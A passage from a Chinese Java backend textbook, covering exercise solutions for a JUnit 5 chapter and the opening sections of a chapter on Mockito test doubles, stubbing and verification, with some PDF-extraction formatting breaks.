识。没有任何引擎认领这个类，它就被静默地忽略了，这不是错误，所以构建成功（48.12 节调试训练的真实 输出是 `Tests run: 0` 加 `BUILD SUCCESS` ）。Vintage 的用途是迁移期的兼容：老项目有大量 JUnit 4 测试 时，加上 `junit-vintage-engine` 让它们先在新平台上运行，再逐步改写；它在 JUnit 6 中已被标记为弃用。 新项目只用 Jupiter：把带进 JUnit 4 的旧依赖用 `<exclusions>` 排除掉，或用 Maven Enforcer 的 `bannedDependencies` 规则禁止 `junit:junit` ，这样错误的 import 在编译阶段就会失败（练习 48-14）。 **练习 48-4 解答**　默认的 `PER_METHOD` 生命周期为每个测试方法新建实例，而 `@BeforeAll` 要在所有实例创建 之前执行，此时没有对象可以调用实例方法，所以只能是 `static` 。 `@TestInstance(PER_CLASS)` 让整个类只 有一个实例： `@BeforeAll` 、 `@AfterAll` 和 `@MethodSource` 的工厂方法都可以是实例方法，昂贵的资源可以放 在实例字段中。风险是实例字段在所有测试之间共享，一个测试修改了它，会影响后面的测试，又回到了

48.6 节“单独通过、一起失败”的问题，必须在 `@BeforeEach` 中自己重置。只有确实需要时才使用它，并保 证共享的状态是只读的。

**练习 48-5 解答**　覆盖率只能说明代码**被执行过**，不能说明结果**被验证过**。两个例子都来自本章的实测： （1）**行覆盖率与分支覆盖率**：去掉特征测试中折扣率为 1.00、1.20、0 的三行后， `LegacyPriceCalculator` 的行覆盖率仍然是 100%，但 `if (rate.compareTo(new BigDecimal("1")) < 0)` 提示 `1 of 2 branches` `missed.` ，“折扣率不小于 1”这条路径一次都没走过。（2）**没有断言的测试**：48.13.5 节的反面教材让 `PriceCalculator` 的行和分支都达到 100%，把满 500 减 60 改成减 50 之后它仍然通过。所以覆盖率应当被 当作“找漏洞的地图”，而不是“质量的证书”。

**练习 48-6 解答**　输出为 `A B C F B D E F` （每个字母一行）。 `A` ： `@BeforeAll` 只执行一次。外层测试 `created` ： `B` （外层 `@BeforeEach` ）、 `C` 、 `F` （ `@AfterEach` ）。嵌套测试 `ship` ：先执行外层的 `@BeforeEach` （ `B` ），再执行嵌套类的 `@BeforeEach` （ `D` ），然后是测试本身（ `E` ），最后外层的 `@AfterEach` 同样会执行（ `F` ）。作者实测，JUnit 先执行外层类自己的测试方法，再执行 `@Nested` 类。这正 是 `OrderTest` 中“已支付的订单”能在外层创建的订单上再执行支付的原因。

**练习 48-7 解答**　（1）**失败**，输出 `expected: <30> but was: <30.00>` ： `BigDecimal.equals` 要求精度也相 同， `30` 的 scale 为 0， `30.00` 为 2（48.11.5 节）。（2）**通过**， `compareTo` 只比较数值；但这种写法失败 时只显示 `expected: <0> but was: <1>` ，不推荐。（3）**通过**，AssertJ 按 `compareTo` 比较。（4）**通过**， `isEqualTo(String)` 先把字符串转成 `BigDecimal` 再用 `equals` 比较， `"30.00"` 与实际值的数值和精度都相 同。 `discountOf` 承诺返回两位小数，所以（4）最能表达契约。

**练习 48-8 解答**　执行 5 次，作者打印出的参数依次是： `code=[PAID] expected=true` 、 `code=[]` `expected=false` 、 `code=[null] expected=false` 、 `code=[null] expected=false` 、 `code=[ paid ]` `expected=true` 。规则是：没有引号的空值是 `null` ； `''` 是空字符串； `nullValues = "N/A"` 让 `N/A` 也变成 `null` ；单引号内的首尾空格会原样保留，不会被去掉。如果被测方法是 `OrderStatus.fromCode` ，第 2 种空字 符串和第 3、4 种 null 都会抛出“订单状态不能为空”，第 5 种会被 `strip()` 处理后解析成功。 **练习 48-9 解答**　作者分别修改代码后实测：（1）检查被删除时， `b` 和 `c` 失败，报错分别是 `Expected` `java.lang.RuntimeException to be thrown, but nothing was thrown.` 和 `Expected`

`java.lang.IllegalStateException to be thrown, but nothing was thrown.` ； `a` **仍然通过**，因为没有异常就 不会进入 catch，里面的断言一次也没有执行，这正是 48.5.5 节警告的写法。（2）条件被改成 `>=` 时，三个 测试**全部通过**（ `Tests run: 3, Failures: 0` ）：扣减 11 件仍然大于库存 10，照样抛异常。缺少的是边界用 例：扣减数量**恰好等于**库存时应当成功，库存变为 0，例如 `keyboard.decreaseStock(10); assertEquals(0,` `keyboard.getStock());` 。另外， `b` 断言的 `RuntimeException` 范围太宽，代码因为别的 bug 抛出空指针异常 时它也会通过，应当断言具体的类型和消息。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 练习 48-10 解答　参考实现（作者在包含 PRODUCT\_NOT\_FOUND 、 ORDER\_NOT\_FOUND 的错误码枚举上运行，9 个用例全部通过）：

**ErrorCodeConventionTest.java** **Java**

class ErrorCodeConventionTest {

 @ParameterizedTest(name = "{0}") @EnumSource(ErrorCode.class)

 void should\_haveErrorStatusAndMessage(ErrorCode code) { assertThat(code.getHttpStatus()).isBetween(400, 599);

 assertThat(code.getDefaultMessage()).isNotBlank(); }

 @ParameterizedTest(name = "{0} 返回 404") @EnumSource(value = ErrorCode.class, mode = EnumSource.Mode.MATCH\_ANY,

 names = ".\*\_NOT\_FOUND") void should\_be404\_when\_notFound(ErrorCode code) {

 assertThat(code.getHttpStatus()).isEqualTo(404); }

}

### MATCH\_ANY 模式下， names 是正则表达式，选出所有名称以 \_NOT\_FOUND 结尾的常量，测试中不需要写 if 。

### 这类“约定测试”保护的不是某一段逻辑，而是团队约定（第 27 章 27.8.3 节的错误码规范）：将来有人新 增 COUPON\_NOT\_FOUND 却误写成 409，或者忘了写默认提示，测试会立刻指出来。

### 练习 48-11 解答　关键代码：

**ProductConstructorTest.java（节选）** **Java**

@ParameterizedTest(name = "名称 \[{0}\] 被拒绝") @NullAndEmptySource

@ValueSource(strings = {" ", "\\t"}) void should\_rejectBlankName(String name) {

 IllegalArgumentException e = assertThrows(IllegalArgumentException.class, () -\> new Product(name, new BigDecimal("1.00"), 1));

 assertEquals("商品名称不能为空", e.getMessage()); }

@Test void should\_updatePrice\_when\_changePrice() {

 Product keyboard = new Product("机械键盘", new BigDecimal("299.00"), 10);

 keyboard.changePrice(new BigDecimal("259.00"));

 assertEquals(new BigDecimal("259.00"), keyboard.getPrice()); }

_// 库存为 -1 时断言消息为“库存不能为负数：-1”，写法相同_

### 作者执行 mvn clean test 后查看报告， Product 的 24 行、12 个分支全部变为绿色。注意

### @NullAndEmptySource 与 @ValueSource 叠加后， name == null \|\| name.isBlank() 的每个分支都被走到 了。

### 练习 48-12 解答　TDD 的轮次可以是：①普通地区 50 元收 10 元（红：类不存在 → 绿：直接返回 10.00）；②99.00 元包邮（红 → 绿：加门槛判断）；③98.99 元仍收运费（直接通过，作为边界文档保 留）；④偏远地区 99.00 元收 25 元（红 → 绿：按 remote 选择门槛和运费）；⑤199.00 元偏远地区包邮；

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### ⑥null 与负数被拒绝；⑦重构：提取常量，把测试合并成表格。最终实现与测试（作者实测 9 个用例全部通 过）：

| **ShippingFeeCalculator.java** |  | **Java** |
| --- | --- | --- |
| public BigDecimal feeFor(BigDecimal payable, boolean |  remote) { |  |
| if (payable == null \|\| payable.signum() \< 0) { |  |  |

 throw new IllegalArgumentException("实付金额不能为空或负数：" + payable); }

 BigDecimal freeFrom = remote ? REMOTE\_FREE\_FROM : NORMAL\_FREE\_FROM; _// 199 或 99_ if (payable.compareTo(freeFrom) \>= 0) {

 return FREE; _// 0.00_ }

 return remote ? REMOTE\_FEE : NORMAL\_FEE; _// 25.00 或 10.00_ }

**ShippingFeeCalculatorTest.java（节选）** **Java**

@ParameterizedTest(name = "实付 {0}，偏远 = {1} → 运费 {2}") @CsvSource({

 "0.00, false, 10.00", "98.99, false, 10.00",

 "99.00, false, 0.00", "99.01, false, 0.00",

 "99.00, true, 25.00", "198.99, true, 25.00",

 "199.00, true, 0.00" })

void should\_chargeFee(BigDecimal payable, boolean remote, BigDecimal expected) { assertThat(calculator.feeFor(payable, remote)).isEqualTo(expected);

}

| 99.00, true |  这一行很关键：它证明偏远地区没有误用普通地区的门槛。 |
| --- | --- |
| **练习 48-13 解答** | 　实现时复用 remaining ，再判断是否需要向上取整： |
|  | **Java** |
| public long | remainingMinutes(LocalDateTime createdAt) { |

 Duration left = remaining(createdAt); long minutes = left.toMinutes(); _// 向下取整的整分钟数_

 return left.equals(Duration.ofMinutes(minutes)) ? minutes : minutes + 1; }

测试用 @CsvSource 列出 PT0S → 30 、 PT14M30S → 16 、 PT15M → 15 、 PT29M59S → 1 、 PT30M → 0 、 PT45M → 0 六组，用 Clock.fixed(CREATED.plus(elapsed), ZoneOffset.UTC) 固定时间，作者实测全部通过。“恰好 15 分钟”和“还剩 1 秒”两行分别守住了“整分钟不进位”和“不足一分钟显示 1”。用 Duration 比较而 不是拿秒数做整数运算，可以连纳秒一起处理正确。

### 练习 48-14 解答　根本原因： org.junit.Before 是 JUnit 4 的注解，Jupiter 引擎不认识它， setUp 从未执

### 行， keyboard 一直是 null，所以第 22 行抛出空指针异常。Java 14 引入、Java 15 起默认开启的“有帮助的 空指针信息”直接点明了 "this.keyboard" is null 。修复：改为 import

### org.junit.jupiter.api.BeforeEach; 并用 @BeforeEach 标注 setUp （方法也不必是 public）。预防：把带 进 JUnit 4 的依赖排除掉。作者去掉 JUnit 4 后再编译这个类，直接得到 cannot find symbol symbol: class Before location: package org.junit ，错误在编译阶段就暴露了，这比运行时的空指针好得多。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

**练习 48-15 解答**　`@Nested` 只能用于**非静态的内部类**。 `static class WhenPaid` 是静态嵌套类，Jupiter 不 把它当作嵌套测试；作为独立的测试类，它又被 surefire 默认的排除规则 `**/*$*` 排除了（48.4 节）。两边 都不管它，所以只运行了外层的 1 个测试。删掉 `static` 后，嵌套测试会运行，并按预期失败。这个错误常 见于凭“静态嵌套类更省资源”的习惯随手加上 `static` 的场景，而且没有任何报错，只能靠 `Tests run` 的 数量发现。

**练习 48-16 解答**　报错说得很清楚：在默认的 `PER_METHOD` 生命周期下，本类中的工厂方法必须是 `static` 。有三种改法：（1）推荐，把 `cases()` 改为 `static Stream<Arguments> cases()` ；（2）在类上加 `@TestInstance(TestInstance.Lifecycle.PER_CLASS)` ，工厂方法就可以是实例方法，但要承担练习 48-4 所说 的共享状态风险；（3）把工厂方法移到另一个类，写成

`@MethodSource("com.example.minimall.TestData#cases")` ，外部工厂方法无论如何都必须是 static。报错中 附带的 `You must configure at least one set of arguments` 是连带的结果：工厂方法调用失败，就没有任 何一组参数。

**练习 48-17 解答**　参考步骤：（1） `mvn test -Dtest=LegacyPriceCalculatorTest` ，确认 17 个测试全绿， 再看一眼覆盖率报告，确认 14 个分支都被覆盖。（2）按 48.15.4 节的四小步重构，每一步运行测试并提 交，提交说明以 `refactor:` 开头，例如 `refactor: extract full-reduction tiers` 。（3）新需求“满 1000 减 150”：先在表格中加入 `999.99 → 939.99` （仍是减 60）、 `1000.00 → 850.00` 、 ` 1250.00  `打八折 → `1000.00 → 850.00` （折后恰好越过新门槛）三行，看到它们变红；再在 `TIERS` 的最前面加一行 `new` `FullReduction(new BigDecimal("1000.00"), new BigDecimal("150.00"))` ，测试变绿，提交说明以 `feat:` 开 头。（4）对比两次提交：重构的那次只有 `main` 中的代码变化，测试一行未动；新需求的那次，测试的改动 就是需求的清单，代码的改动只有一行。档位表的价值也在这里体现出来了：如果还是嵌套的 if/else，新增 一档要改三层条件。

**练习 48-18 解答**　这是开放题，评价标准有三条：**选得对**，优先选择规则多、出错代价高的代码，例如金额 与库存的计算、状态流转、权限判断，而不是 getter；**测得透**，每个类都要有等价类与边界值的用例，异常 路径检查消息或错误码，与时间有关的逻辑注入 `Clock` ；**说得清**，说明中要指出哪些未覆盖的代码不值得测 试及其理由，例如只做字段搬运的 DTO 转换、框架回调的样板代码、永远走不到的枚举默认分支，以及“未 来通过集成测试覆盖”的 Mapper 与 Controller（第 49 章）。如果补测试的过程中发现某个类很难测试， 例如在方法内部直接 `new` 外部客户端、直接调用 `now()` ，把它记录下来，这正是第 49 章 Mockito 和第 55 章重构要解决的问题。

**知识连接** **本章知识的后续应用**

- **第 49 章 Mockito 与 Spring Boot 测试**：用测试替身隔离数据库、外部 API 和时间，学习 `@WebMvcTest` 、 `@MybatisTest` 、Testcontainers，把本章的测试金字塔落到 Spring Boot 项目的每 一层。
- **第 53 章 CI/CD**：在 GitHub Actions 中运行 `mvn verify` ，展示 surefire 的 XML 报告，把 JaCoCo 门禁作为合并条件。
- **第 55 章 代码质量与重构**：在特征测试的保护下应用更多重构手法。
- **第 57 章 后端进阶实战**：定时任务、幂等设计中与时间、重复请求有关的逻辑，继续使用注入 `Clock` 和边界值测试。
- **第 65 章 综合项目（四）**：为 LearnHub 编写完整的测试套件，并在 CI 中执行。

## Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

**PHASE 7 · TESTING · 测试**

**第 49 章**

# Mockito 与 Spring Boot 测试

_Chapter 49 · Mockito & Spring Boot Testing_

**本章学习目标**

- 解释单元测试为什么要隔离数据库、外部系统、时间与随机数，并能区分 Dummy、Stub、Fake、 Mock、Spy 五种测试替身。
- 使用 Mockito 的 mock、打桩、验证、参数匹配器、注解与 ArgumentCaptor，为 MiniMall 的 `OrderService` 编写快速、确定的单元测试，并遵守匹配器的混用规则。
- 判断“该 mock 什么、不该 mock 什么”，识别过度 mock 的测试，并用真实运行结果说明它为什 么既漏掉 bug、又阻碍重构。
- 比较 `@SpringBootTest` 、 `@WebMvcTest` 、 `@MybatisTest` 的加载范围与启动成本，为每一层选择合适 的测试方式，并理解测试上下文缓存。
- 用 MockMvc 与 `@MockitoBean` 测试 Controller 的状态码、响应头、JSON、参数校验与统一错误响 应。
- 在切片测试中加载自己的安全配置，用 `@WithMockUser` 、自定义安全注解和真实签发的 JWT 测试 401、403 与资源归属。
- 说出 H2 与 MySQL 的真实差异，用 Testcontainers 与 `@ServiceConnection` 编写数据库集成测 试，并用 `@Sql` 、测试事务与数据构建器管理测试数据。
- 排查 `@InjectMocks` 字段为 null、 `UnnecessaryStubbingException` 、 `InvalidUseOfMatchersException` 、切片测试缺少 Bean、MockMvc 全部 401/403、找不到 Docker 环境等常见问题。

**知识连接** **本章在路线图中的位置**

- **前置知识**：第 28 章（构造器注入）；第 30 章（自动配置与 `contextLoads` 冒烟测试）；第 31、32 章（MockMvc 初步、Service 的纯单元测试与 `@WebMvcTest` 初步）；第 33 章（ `@MybatisTest` 与 `Replace.NONE` ）；第 34、35 章（参数校验与统一错误响应）；第 39 章（下单事务、 `@TransactionalEventListener` 与测试事务）；第 40–42 章（安全过滤器链、JWT 过滤器、 `@WithMockUser` 与 `@WithMiniMallUser` ）；第 48 章（JUnit 5、AssertJ、AAA 结构、测试金字塔、 注入 `Clock` ）。
- **本章解决的问题**：第 48 章教会了你“怎样写一个测试”，可是 MiniMall 的业务代码几乎都依赖数 据库、消息、时间和安全上下文。本章回答三个更实际的问题：怎样把依赖替换掉，让 Service 的规 则在几十毫秒内被验证；哪些东西绝对不能替换，否则测试只是在测 mock；怎样用 Spring Boot 的测试切片和真实数据库，把“替换掉的部分”再补回来。
- **后续应用**：第 51 章安装 Docker 后，本章的 Testcontainers 测试就能在本机运行；第 53 章在 GitHub Actions 中按“单元 → 切片 → 集成”分层运行测试；第 55 章依靠测试保护重构；第 57

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

章用同样的方法测试外部 API 调用与幂等；第 62–65 章为 LearnHub 编写完整的测试套件。

本章所有测试都在配套工程 配套源码/章节示例`/ch49-mockito-spring-test/` 中真实运行过：Spring Boot 3.5.16、JDK 21， `mvn verify` 共运行 48 个测试，其中 1 个需要 Docker 的容器测试在本机被自动跳过。数 据库测试默认使用 H2，也在真实的 MySQL 8.4 上完整跑通过一遍（49.13 节）。

### 49.1 为什么需要 Mock MUST KNOW

### 49.1.1 痛点：直接测试真实的 OrderService

回顾第 39 章的下单流程： `OrderService.createOrder` 按商品 id 升序逐个条件扣减库存，读取商品名称和价 格生成快照，计算总金额，保存订单和明细，最后发布 `OrderCreatedEvent` ，由监听器在事务提交之后发送通 知。第 39 章用 `@SpringBootTest` 连接真实 MySQL 验证了事务的提交与回滚，这是必要的，但如果“总金 额算得对不对”“库存不足时报什么错”这类规则也全部这样测试，很快就会遇到四个问题：

1. **慢**：每个测试类都要启动 Spring 容器、连接数据库、执行种子脚本。本章工程在笔者机器上的实测是： 一个完整上下文启动 7 秒左右，而一个纯 Mockito 单元测试只要几毫秒到几十毫秒。
2. **不确定**：订单号由“UTC 毫秒时间 + 6 位随机数”组成，创建时间取自系统时钟，每次运行都不一样，断 言只能写得含糊。
3. **难以构造**：要测“第二件商品库存不足”，就得先把数据库里某个商品的库存改成恰好不够；要测“数据 库超时”，几乎无法在真实数据库上稳定地制造出来。
4. **有副作用**：下单成功会发送通知。如果通知系统是真实的短信网关，跑一次测试就给真实用户发一条短 信。

这四个问题的根源相同：被测代码和它的**依赖（Dependency）**绑在了一起。单元测试想验证的是 `OrderService` 自己的逻辑，而不是 MySQL、短信网关和系统时钟。

### 49.1.2 四类需要隔离的依赖

| **依赖** | **MiniMall 中的例子** | **不隔离的后果** | **本章的做法** |
| --- | --- | --- | --- |
| 数据库 | `ProductMapper` 、`OrderMapper` | 慢、要准备数据、难以制造故障 | 单元测试中用 Mockito 替换；Mapper 自己用切片测试 |
| 外部系统 | `NotificationSender` （短信、推送） | 产生真实副作用、依赖网络 | 任何层次的测试中都替换 |
| 时间 | `LocalDateTime.now()` | 断言随时间变化，跨天、跨月时偶尔失败 | 注入 `Clock` ，测试中用 `Clock.fixed` |
| 随机数 | 订单号后 6 位 | 无法断言具体值 | 只断言格式，或替换生成器 |

时间和随机数最容易被忽视，因为它们藏在一行看似无害的代码里：

**Java**

` //  `_隐藏的依赖：测试无法控制“现在”和随机数_ `order.setCreatedAt(LocalDateTime.now());`

```
String suffix = String.format("%06d", ThreadLocalRandom.current().nextInt(1_000_000));
```

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试 ` //  `_显式的依赖：_` Clock  `_与_`  OrderNoGenerator  `_都从构造器注入，测试时可以替换_

```
order.setCreatedAt(LocalDateTime.now(clock));order.setOrderNo(orderNoGenerator.next());
```

第 48 章已经用注入 `Clock` 解决过“时间相关的不稳定测试”。本章的 `OrderService` 把时钟和订单号生成 器都放进构造器，测试就能把“现在”固定为书中约定的 2026-03-15 08:30:00.700（UTC），把订单号固 定为一个已知的字符串。**依赖越显式，代码越容易测试**，这正是第 28 章坚持构造器注入的原因之一。

**通俗理解** **拍电影时的替身演员** 拍一场“男主角从三楼跳下”的戏，导演不会让主演真的跳：危险、昂贵、拍砸了还得重来。替身演员 穿上同样的衣服完成这个动作，镜头只拍到需要的部分。

测试替身（Test Double）就是代码里的替身演员。被测的 `OrderService` 是主角， `OrderMapper` 、短信 网关这些依赖是“危险动作”，测试时换成一个按剧本行事的替身。回到技术上：替身实现了与真实依 赖相同的接口或类型，但行为完全由测试控制——让它返回什么、抛出什么异常、记录被调用了几次， 都由测试说了算。

### 49.1.3 隔离的边界与代价

用替身隔离依赖之后，测试结构变成下面这样：被测对象是真实的，它周围的协作者是替身，测试代码既能 “喂给”替身数据，又能事后检查替身收到了什么。

ProductMapper 替身：返回 1 表示扣减成功

Clock.fixed OrderNoGenerator 真实的固定时钟 OrderService 替身：返回固定订单号

真实对象

OrderMapper

事后检查

替身：记录保存了什么

OrderServiceTest 准备数据、调用、断言

ApplicationEventPublisher

事后检查

替身：记录发布的事件

注意图中的 `Clock` ：它没有被替身取代，而是一个真实的、行为固定的时钟对象。并不是所有依赖都应该交 给 Mockito，49.7 节会专门讨论这条界线。

隔离也有代价。替身是按“我们以为的依赖行为”编写的：我们以为 `decreaseStock` 在库存不足时返回 0， 以为 SQL 写得正确，以为事务会回滚。单元测试证明的是“**在这些假设成立时**，Service 的逻辑是对的”，

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

假设本身必须由另一类测试来验证——Mapper 切片测试验证 SQL，集成测试验证事务与配置。这就是测试 金字塔要分层的原因（49.15 节）。

**开发者思维** **Mock 掉数据库，测试还有意义吗？** 有意义，但意义有边界。 `OrderService` 里真正属于“业务”的东西是：合并同一商品、按 id 升序扣 减、扣减失败时区分三种原因、用扣减之后读到的价格计算金额、订单状态从 `PENDING_PAYMENT` 开始。 这些规则与 MySQL 无关，用替身测试又快又准，任何一条写错都会立刻暴露。（“合并同一商品”沿 用第 39 章的写法，与第 27 章契约“重复商品返回 400”不同，差异与按契约的做法见第 39 章

39.11.2 节。） 数据库层面的东西——条件 UPDATE 是否正确、DATETIME 怎样保存、并发时会不会超卖——替身无 法告诉你。正确的做法不是“要么全 mock、要么全真实”，而是**让每种测试只回答它擅长回答的问** **题**：Service 单元测试回答“规则对不对”，Mapper 测试回答“SQL 对不对”，集成测试回答“装配 在一起之后对不对”。

### 49.2 测试替身：Dummy、Stub、Fake、Mock、Spy SHOULD KNOW

“测试替身”这一术语和下面五种分类来自 Gerard Meszaros 的《xUnit Test Patterns》，Martin Fowler 的文章“Mocks Aren't Stubs”让它广为人知。日常交流中大家常把所有替身都叫“mock”，但在讨论测试 设计时，分清它们能让你说清楚“这个替身在测试里扮演什么角色”。

| **替身** | **它做什么** | **MiniMall 中的例子** | **测试会检查它吗** |
| --- | --- | --- | --- |
| Dummy（哑元） | 只为填满参数列表，从不被使用 | 测试 `getOrder` 时传入的 `OrderNoGenerator` 、`ApplicationEventPublisher` | 不会 |
| Stub（桩） | 对调用返回预先设定的答案 | “ `findById(5L)` 返回折叠屏 Fold 2” | 不检查，只提供数据 |
| Fake（伪实现） | 真正能工作，但走了捷径 | `Clock.fixed(...)` 、第 32 章的内存仓储、H2内存数据库 | 不检查，像真实对象一样使用 |
| Mock（模拟对象） | 记录收到的调用，测试事后验证 | “通知发送器恰好被调用一次，参数是这个事件” | 检查交互 |
| Spy（间谍） | 包装真实对象，记录调用，可以只替换部分方法 | `spy(new ArrayList<>())` 后只替换 `size()` | 检查交互，其余行为是真实的 |

用 Mockito 的 `mock(...)` 创建出来的对象，既可以当 Stub 用（只打桩、不验证），也可以当 Mock 用（只 验证、不打桩），还可以当 Dummy 用（什么都不做）。**角色由用法决定，而不是由创建方式决定。** 手写的 Stub 和 Fake 也完全合法，有时比 Mockito 更清晰：

**Java**

` //  `_手写_`  Stub `_：任何商品都能扣减成功（只为测试“成功路径”提供答案）_ `class` `AlwaysInStockProductMapper` `implements` `ProductMapper` {

 `@Override` `public` `int` `decreaseStock(Long id, int quantity) { return` `1; }` `// findById`_、_`restoreStock`_、_` searchByName  `_同样返回固定值，略_

```
}
```

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试 `// Fake`_：_` JDK  `_自带的固定时钟，是真正能工作的_`  Clock  `_实现_

```
Clock clock = Clock.fixed(Instant.parse("2026-03-15T08:30:00.700Z"), ZoneOffset.UTC);
```

`Clock.fixed` 是一个经常被忽视的 Fake：它实现了 `Clock` 的全部行为，只是“时间永远不走”。第 32 章用 `InMemoryProductRepository` 代替 MySQL 仓储，H2 用内存代替磁盘上的数据库，也都属于 Fake。Fake 的 优点是测试读起来像在使用真实对象；缺点是它本身也是代码，需要维护，而且可能与真实实现有差异——

49.13 节会看到 H2 与 MySQL 的三处真实差异。

**通俗理解** **消防演习中的五种“道具”** 消防演习里，签到表上占位的空椅子是 Dummy；广播里提前录好的“请从东侧楼梯撤离”是 Stub；用 烟饼制造的真实烟雾是 Fake（真的有烟，只是不会着火）；在每个出口记录“谁在几点通过”的安全员 是 Mock；混在人群中、照常撤离但暗中观察的督导员是 Spy。

技术上，区分标准只有两条：替身是否**提供数据**（Stub、Fake），是否**被事后检查**（Mock、Spy）。

**面试提示** **Mock 和 Stub 的区别** 面试官问“Mock 和 Stub 有什么区别”，标准回答是：Stub 为被测代码提供预设的返回值，测试断言 的是被测代码的**状态或结果**；Mock 记录交互，测试断言的是被测代码**有没有以正确的方式调用依赖**。 再补一句“Mockito 创建的对象两种角色都能扮演，同一个替身最好只扮演一种”，并举出“ `findById` 返回商品是 Stub、验证通知被发送是 Mock”的例子，回答就很完整了。

### 49.3 Mockito 基础 MUST KNOW

**Mockito** 是 Java 生态中使用最广的模拟框架（Mocking Framework）：它在运行时为一个接口或类生成替 身对象，让你用几行代码规定替身的行为，并在事后检查替身被怎样调用过。 `spring-boot-starter-test` 已 经包含了它，Spring Boot 3.5.16 管理的版本是 Mockito 5.17.0，不需要额外添加依赖。 一个 Mockito 测试总是由三个动作组成：**创建替身（mock）→ 打桩（stub）→ 验证（verify）**。下面的例 子都来自配套工程的 `basics/MockitoBasicsTest` ，它不启动 Spring，只用 Mockito 和 JUnit 5。

### 49.3.1 mock：创建替身与默认返回值

`src/test/java/com/example/minimall/basics/MockitoBasicsTest.java`**（节选）** **Java** `@Test`

`void` `unstubbedMethodsReturnEmptyValues() {` ` ProductMapper productMapper = mock(ProductMapper.class);        `` // ①  `_创建替身_

```
    System.out.println("findById      -> " + productMapper.findById(5L));
    System.out.println("decreaseStock -> " + productMapper.decreaseStock(5L, 1));
```

`     System.out.println("searchByName  -> " + productMapper.searchByName( `"鼠标"`));` `     System.out.println("mock  `的类型`    -> " + productMapper.getClass().getName()); `

```
}
```

运行结果：

```
findById      -> Optional.emptydecreaseStock -> 0
```

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

searchByName -\> \[\] mock 的类型 -\> com.example.minimall.mapper.ProductMapper$MockitoMock$WPQ0WUOt

mock(ProductMapper.class) 返回的是 Mockito 在运行时生成的一个类的实例（类名中的 $MockitoMock$ 后 缀每次运行都不同），它实现了 ProductMapper 的所有方法。**没有打桩的方法不会抛异常，而是返回“空** **值”**： int 、 long 等基本类型及其包装类型（ Integer 、 Long ……）得到 0， boolean 、 Boolean 得到 false ，集合得到空集合， Optional 得到 Optional.empty() ， Stream 得到空流，其他返回对象的方法（如 String 、 BigDecimal 、实体）得到 null 。

### 这条默认规则很友好，也很危险。 decreaseStock 没有打桩时返回 0，而在 OrderService 里，0 恰好表示 “扣减失败”。49.8 节的一个测试就有意利用了这一点；如果是无意的，你会看到一个莫名其妙的“库存不 足”异常，却想不通测试明明没有设置库存。

## 49.3.2 打桩：when/thenReturn/thenThrow

### 打桩（Stubbing）就是告诉替身“被这样调用时，这样回答”：

**MockitoBasicsTest.java（节选）** **Java**

@Test void stubThenVerify() {

 ProductMapper productMapper = mock(ProductMapper.class); _// ② 打桩：规定“被这样调用时，这样回答”_

 when(productMapper.decreaseStock(5L, 2)).thenReturn(1); when(productMapper.findById(99L)).thenThrow(new QueryTimeoutException("模拟数据库超时"));

 assertThat(productMapper.decreaseStock(5L, 2)).isEqualTo(1); assertThat(productMapper.decreaseStock(5L, 3)).isZero(); _// 参数不同：默认值 0_ assertThatThrownBy(() -\> productMapper.findById(99L))

 .isInstanceOf(QueryTimeoutException.class) .hasMessage("模拟数据库超时");

 _// ③ 验证：检查“有没有被这样调用过、调用了几次”_ verify(productMapper).decreaseStock(5L, 2); _// 等价于 times(1)_ verify(productMapper, times(2)).decreaseStock(eq(5L), anyInt());

 verify(productMapper, atLeastOnce()).findById(99L); verify(productMapper, never()).restoreStock(anyLong(), anyInt());

}

### 要点有三个：

- **桩是按参数匹配的**。 decreaseStock(5L, 2) 返回 1， decreaseStock(5L, 3) 没有匹配的桩，回到默认值 0。参数用 equals 比较：被测代码传入的 Long 值只要等于 5，就能命中这个桩。
- **thenThrow 让依赖抛出异常**。 QueryTimeoutException 属于 Spring 的数据访问异常体系（第 33 章介绍

### 过 MyBatis-Spring 会把底层异常翻译成 DataAccessException 的子类）。在真实数据库上制造一次查询 超时很难，在替身上只要一行。

- **连续打桩**： thenReturn(1, 1, 0) 让前两次调用返回 1、之后一直返回 0，适合模拟“库存只够卖两 次”：

**Java**

when(productMapper.decreaseStock(anyLong(), eq(1))).thenReturn(1, 1, 0);

Java 后端开发完整自学教材 · 第四卷 第 49 章 Mockito 与 Spring Boot 测试

第 1 次扣减 -\> 1 第 2 次扣减 -\> 1

第 3 次扣减 -\> 0 第 4 次扣减 -\> 0

### 最后一个值会一直重复下去，所以第 4 次仍然是 0。

## 49.3.3 验证：verify、times、never、atLeastOnce

### 验证（Verification）检查替身收到的调用。 verify(mock).方法(参数) 默认要求“恰好被这样调用了一 次”，第二个参数可以换成其他次数模式：

| **写法** | **含义** | **典型用途** |
| --- | --- | --- |
| verify(m).foo() | 恰好一次，等价于 times(1) | 订单恰好保存一次 |
| verify(m, times(2)).foo() | 恰好 n 次 | 两件商品各扣减一次 |
| verify(m, never()).foo() | 从未调用 | 库存不足时没有保存订单 |
| verify(m, atLeastOnce()).foo() | 至少一次 | 重试逻辑至少尝试过 |
| verify(m, atMost(3)).foo() | 至多 n 次 | 重试不超过上限 |
| verifyNoInteractions(m) | 这个替身完全没被碰过 | 校验失败时 Service 没被调用 |
| verifyNoMoreInteractions(m) | 除了已验证的，再没有别的调用 | 慎用，见 49.7 节 |

### 验证失败时，Mockito 会列出“期望的调用”和“实际发生的调用”，并给出调用所在的代码行，排查时先 读这两部分。

### 常见错误 verify(never()) 遇上重载方法：一个永远通过的断言

### 错误写法：想确认“库存不足时没有发布事件”，写了下面这一行：

**Java**

verify(eventPublisher, never()).publishEvent(any());

### 后果：即使事件已经发布，这个断言也会通过。笔者用一个先发布事件、再验证的测试实测，第一行

### verify 通过了，把参数换成 any(Object.class) 之后才失败（真实输出，节选；包名用 ... 省略，长 行做了折行）：

\>\>\> verify(never()).publishEvent(any()) 通过了 org.mockito.exceptions.verification.NeverWantedButInvoked:

applicationEventPublisher.publishEvent( \<any java.lang.Object\>

); Never wanted here:

